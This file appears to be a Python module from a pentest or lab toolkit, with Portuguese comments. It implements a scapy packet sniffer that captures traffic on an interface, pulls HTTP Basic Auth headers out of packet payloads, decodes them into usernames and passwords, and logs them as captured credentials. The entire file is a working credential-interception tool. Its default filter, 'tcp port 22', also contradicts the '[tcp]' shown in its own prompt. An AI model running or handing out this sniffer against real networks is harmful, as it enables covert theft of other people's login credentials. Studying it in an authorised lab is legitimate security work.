import helpers
import base64
from scapy.all import sniff, IP, Raw

def extrair_credencial_basic_auth(payload_texto):
    """
    Procura um cabecalho 'Authorization: Basic ...' no texto do pacote
    e devolve o usuario:senha decodificado, ou None se nao encontrar.
    """
    for linha in payload_texto.splitlines():
        if linha.startswith("Authorization: Basic "):
            codificado = linha.replace("Authorization: Basic ", "").strip()
            try:
                decodificado = base64.b64decode(codificado).decode()
                return decodificado
            except Exception:
                return None
            
    return None

def processar_pacotes(pacote, linhas_relatorio):
    """
    Callback(funcao de retorno) chamado pelo scapy para CADA pacote capturado.
    Analisa o pacote e imprime um resumo na tela.
    """

    if not pacote.haslayer(IP):
        return

    origem = pacote[IP].src
    destino = pacote[IP].dst

    linha = f"{origem} -> {destino}"

    if pacote.haslayer(Raw):

        dados = bytes(pacote[Raw].load)

        try:
            texto_transcrito = dados.decode("utf-8", errors="ignore")
        except Exception:
            texto_transcrito = ""

        
        credencial = extrair_credencial_basic_auth(texto_transcrito)

        if credencial:
            linha += f" [CREDENCIAL CAPTURADA: {credencial}]"
            print(" " + linha)
            linhas_relatorio.append(linha)
            return

    print(" " + linha)
    linhas_relatorio.append(linha)  


def executar():
    helpers.aviso_etico()
    helpers.banner("Packet Sniffer")

    interface = input("Interface de rede selecionada: ").strip() or "eth1"

    filtro = input("Filtro (ex: tcp port 80) [tcp]: ").strip() or "tcp port 22"

    quantidade = int(input("Quantos pacotes capturar? ").strip() or 30)

    print(f"\nCapturando {quantidade} pacotes em {interface} (filtro: {filtro})...")
    print("Gere trafego agora (ex.: faca um login no alvo) ...\n")

    linhas_relatorio = []

    # prn=... define a funcao chamada a cada pacote capturado.
    # lambda p: ... repassa o pacote junto com a lista do relatorio.
    sniff(
        iface = interface,
        filter = filtro,
        count = quantidade,
        prn = lambda p: processar_pacotes(p, linhas_relatorio),
        timeout=30
    )

    print(f"\nCaptura finalizada. {len(linhas_relatorio)} pacotes registrados")
    helpers.salvar_resultados("Sniffer", "\n".join(linhas_relatorio))